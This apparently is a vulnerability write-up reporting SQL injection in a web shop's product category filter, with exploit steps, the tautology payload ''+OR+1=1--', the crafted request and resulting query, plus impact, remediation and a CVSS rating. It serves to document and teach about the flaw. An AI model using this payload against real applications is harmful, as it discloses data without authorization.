# Title: SQL Injection in Product Category Filter Allowing Retrieval of Hidden Data

## Description
The application is vulnerable to SQL Injection in the product category filter parameter. User-supplied input is incorporated directly into a backend SQL query without proper validation or parameterization.

The application executes the following query when a category is selected:

```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

By injecting SQL syntax into the `category` parameter, an attacker can modify the logic of the query and retrieve products that are not intended to be visible to users, including unreleased products.

## Steps to Exploit
1. Navigate to the product listing page.
2. Select any product category (e.g., "Gifts").
3. Intercept the request using Burp Suite (or observe the `category` parameter in the URL).
4. Locate the `category` parameter.
5. Modify the parameter value to: `'+OR+1=1--`
6. Forward the modified request.
7. Observe that the response now displays products from all categories, including unreleased products.

## Proof of Concept

**Payload:**
```
'+OR+1=1--
```

**Request:**
```
GET /filter?category='+OR+1=1-- HTTP/1.1
```

**Original Query:**
```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

**Modified Query:**
```sql
SELECT * FROM products WHERE category = '' OR 1=1--' AND released = 1
```

The `OR 1=1` condition is always true, so every row is returned, and the `--` comment neutralises the trailing `AND released = 1` clause so that unreleased products are also disclosed.

![0101](images/0101.png)

## Impact
- Unauthorized access to sensitive information.
- Exposure of unreleased or restricted products.
- Potential disclosure of business-sensitive data.
- May serve as an entry point for more advanced SQL Injection attacks (UNION-based extraction, authentication bypass, blind exfiltration).
- Loss of confidentiality and trust in the application.

## Mitigation / Remediation
1. Use parameterized queries (prepared statements) for all database interactions.
2. Implement strict server-side input validation and allow-listing of category values.
3. Apply the principle of least privilege to database accounts.
4. Implement secure coding practices and regular code reviews.

## CVSS Score
**CVSS v3.1 Score: 7.5 (High)**
**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`

### CVSS Justification
- **Attack Vector: Network** — Exploitable remotely through a web request.
- **Attack Complexity: Low** — No special conditions required.
- **Privileges Required: None** — Attacker does not need authentication.
- **User Interaction: None** — No user action required.
- **Scope: Unchanged** — Impact remains within the application's authorization scope.
- **Confidentiality Impact: High** — Full disclosure of hidden/unreleased database records.
- **Integrity Impact: None** — No modification of data in this attack.
- **Availability Impact: None** — No service disruption observed.
